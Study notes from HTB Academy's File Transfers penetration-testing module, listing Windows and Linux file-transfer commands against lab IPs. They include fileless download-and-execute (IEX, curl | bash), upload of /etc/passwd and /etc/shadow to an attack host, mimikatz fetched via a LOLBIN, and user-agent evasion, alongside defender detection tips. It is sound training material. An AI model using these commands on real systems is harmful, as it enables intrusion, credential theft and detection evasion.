# File Transfers (HTB Academy)

| | |
|---|---|
| Platform | HTB Academy (CPTS path) |
| Module | File Transfers |
| Date | 2026-11-29 |
| Key techniques | PowerShell web downloads, SMB / FTP / WebDAV, base64, scp, nc / ncat, /dev/tcp, LOLBAS / GTFOBins, user-agent evasion |

## Summary

Module notes on moving files to and from a target on Windows and Linux: web (HTTP/S), SMB, FTP, WebDAV, SSH, netcat, encrypted transfers, catching uploads, plus how defenders detect transfers and how to evade them. The core idea is a fallback chain — when the obvious method is blocked or monitored, reach for the next one.

> No module answers, flags or lab credentials here, following HTB Academy's rules.

## Core idea

- **Download** = pull a file onto the target. **Upload** = push a file off the target to the attack host.
- Firewalls usually allow outbound HTTP (80) / HTTPS (443) but block odd ports like SMB (445) and FTP (21).
- Know several methods so a blocked port or a watchful SOC never leaves you stuck.

## Windows downloads

### Base64 (no network)

```bash
# attack host - encode
cat id_rsa | base64 -w 0 ; echo
```
```powershell
# windows - decode
[IO.File]::WriteAllBytes("C:\Users\Public\id_rsa",[Convert]::FromBase64String("<b64>"))
Get-FileHash C:\Users\Public\id_rsa -Algorithm md5   # verify
```
cmd.exe caps at 8,191 chars, so this breaks on large files.

### PowerShell web

```powershell
# download to disk
(New-Object Net.WebClient).DownloadFile('<url>','C:\Users\Public\out.ps1')
# fileless - run straight in memory
IEX (New-Object Net.WebClient).DownloadString('<url>')
# slower alias, iwr / curl / wget
Invoke-WebRequest <url> -OutFile out.ps1
```

| Error | Fix |
|---|---|
| IE first-launch not complete | add `-UseBasicParsing` |
| SSL/TLS trust fails | `[System.Net.ServicePointManager]::ServerCertificateValidationCallback = {$true}` |

### SMB

```bash
# attack host - share, add -user/-password since new Windows blocks guest
sudo impacket-smbserver share -smb2support /tmp/smbshare -user test -password test
```
```cmd
net use n: \\10.10.10.10\share /user:test test
copy n:\nc.exe
```

### FTP

```bash
sudo python3 -m pyftpdlib --port 21        # add --write for uploads
```
```powershell
(New-Object Net.WebClient).DownloadFile('ftp://10.10.10.10/file.txt','C:\Users\Public\file.txt')
```

## Windows uploads

```powershell
# base64 a file to paste back on the attack host
[Convert]::ToBase64String((Get-Content -path "C:\Windows\System32\drivers\etc\hosts" -Encoding byte))

# web upload via PSUpload.ps1 to python uploadserver
IEX(New-Object Net.WebClient).DownloadString('https://raw.githubusercontent.com/juliourena/plaintext/master/Powershell/PSUpload.ps1')
Invoke-FileUpload -Uri http://10.10.10.10:8000/upload -File C:\Windows\System32\drivers\etc\hosts
```

**WebDAV** = SMB over HTTP, bypasses a blocked 445:
```bash
sudo wsgidav --host=0.0.0.0 --port=80 --root=/tmp --auth=anonymous
```
```cmd
copy C:\file.zip \\10.10.10.10\DavWWWRoot\
```

## Linux downloads

| Method | Command | Note |
|---|---|---|
| base64 | `echo -n '<b64>' \| base64 -d > file` | no network |
| wget | `wget <url> -O /tmp/out` | capital `-O` |
| curl | `curl -o /tmp/out <url>` | lowercase `-o` |
| fileless | `curl <url> \| bash` / `wget -qO- <url> \| python3` | nothing hits disk |
| /dev/tcp | see below | pure bash, no tools |
| scp | `scp user@IP:/path/file .` | over SSH |

```bash
# /dev/tcp download when no curl/wget/nc exist
exec 3<>/dev/tcp/10.10.10.32/80
echo -e "GET /LinEnum.sh HTTP/1.1\n\n">&3
cat <&3
```

Download with Python:
```bash
python3 -c "import urllib.request; urllib.request.urlretrieve('http://IP/flag.txt','flag.txt')"
```

## Linux uploads

```bash
# quick web server to pull a file off the target
python3 -m http.server        # python3
php -S 0.0.0.0:8000           # php
ruby -run -ehttpd . -p8000    # ruby

# https upload server with a self-signed cert
openssl req -x509 -out server.pem -keyout server.pem -newkey rsa:2048 -nodes -sha256 -subj '/CN=server'
sudo python3 -m uploadserver 443 --server-certificate ~/server.pem
curl -X POST https://10.10.10.10/upload -F 'files=@/etc/passwd' -F 'files=@/etc/shadow' --insecure

# scp
scp /etc/passwd htb-student@10.10.10.10:/home/htb-student/
```

## Netcat / Ncat

Pick which side listens based on which direction the firewall allows.

```bash
# target listens, attacker sends
nc -l -p 8000 > file.exe                  # target (ncat: add --recv-only)
nc -q 0 10.10.10.10 8000 < file.exe       # attacker (ncat: --send-only)

# attacker listens, target connects (firewall blocks inbound to target)
sudo nc -l -p 443 -q 0 < file.exe         # attacker
nc 10.10.10.10 443 > file.exe             # target

# no nc on target - bash /dev/tcp
cat < /dev/tcp/10.10.10.10/443 > file.exe
```

## Other Windows methods

```powershell
# PowerShell Remoting / WinRM (5985 / 5986) - windows to windows
$Session = New-PSSession -ComputerName DATABASE01
Copy-Item -Path C:\file.txt -ToSession $Session -Destination C:\Users\Administrator\Desktop\
Copy-Item -Path "C:\...\DATABASE.txt" -Destination C:\ -FromSession $Session
```

```bash
# RDP with a mounted local folder, then browse \\tsclient\ in the session
xfreerdp /v:10.10.10.10 /u:administrator /p:'Password0@' /drive:linux,/home/user/share
```

## Encrypted transfers

```powershell
# windows - Invoke-AESEncryption.ps1
Import-Module .\Invoke-AESEncryption.ps1
Invoke-AESEncryption -Mode Encrypt -Key "p4ssw0rd" -Path .\scan-results.txt   # -> .aes
```
```bash
# linux - openssl
openssl enc -aes256 -iter 100000 -pbkdf2 -in /etc/passwd -out passwd.enc
openssl enc -d -aes256 -iter 100000 -pbkdf2 -in passwd.enc -out passwd
```
Use a strong unique password per engagement. Never exfil real PII, use dummy data for DLP testing.

## Catching uploads (nginx PUT)

```nginx
# /etc/nginx/sites-available/upload.conf
server {
    listen 9001;
    location /SecretUploadDirectory/ {
        root    /var/www/uploads;
        dav_methods PUT;
    }
}
```
```bash
sudo mkdir -p /var/www/uploads/SecretUploadDirectory
sudo chown -R www-data:www-data /var/www/uploads/SecretUploadDirectory
sudo ln -s /etc/nginx/sites-available/upload.conf /etc/nginx/sites-enabled/
sudo rm /etc/nginx/sites-enabled/default      # free port 80 on pwnbox
sudo systemctl restart nginx
curl -T /etc/passwd http://localhost:9001/SecretUploadDirectory/users.txt
```
nginx over apache — apache executes anything ending in `.php` (web-shell risk) and lists directories by default.

## Detection and evasion

Every HTTP client leaks a **user-agent** fingerprint:

| Tool | User-Agent |
|---|---|
| Invoke-WebRequest | `...WindowsPowerShell/5.1...` |
| certutil | `Microsoft-CryptoAPI/10.0` |
| BITS | `Microsoft BITS/7.8` |
| WinHttpRequest | `...WinHttp.WinHttpRequest.5` |

Blacklisting command lines is easy to bypass (case obfuscation); whitelisting is stronger but time-consuming.

**Evasion:**
```powershell
# spoof user agent to look like Chrome
$UserAgent = [Microsoft.PowerShell.Commands.PSUserAgent]::Chrome
Invoke-WebRequest http://10.10.10.32/nc.exe -UserAgent $UserAgent -OutFile "C:\Users\Public\nc.exe"

# LOLBIN - trusted signed binary with download ability (dodges app whitelisting)
GfxDownloadWrapper.exe "http://10.10.10.132/mimikatz.exe" "C:\Temp\nc.exe"
```
- Windows LOLBINs: **lolbas-project.github.io**
- Linux: **gtfobins.github.io** (~40 binaries with file-transfer tricks)

## Lessons learned

- `-O` (wget) vs `-o` (curl) for output filename — easy to mix up.
- SMB is king on Windows networks but new builds block unauthenticated guest; set a user/password on the Impacket server.
- When every tool is gone, `/dev/tcp` still works as long as bash is present.
- Fileless (`IEX` / `| bash`) and base64 are what real malware uses to dodge AV — nothing lands on disk.
- **Defender view:** watch user-agent strings in a SIEM, whitelist known-good binaries, and flag transfer tools (certutil, BITS) reaching out to odd IPs.
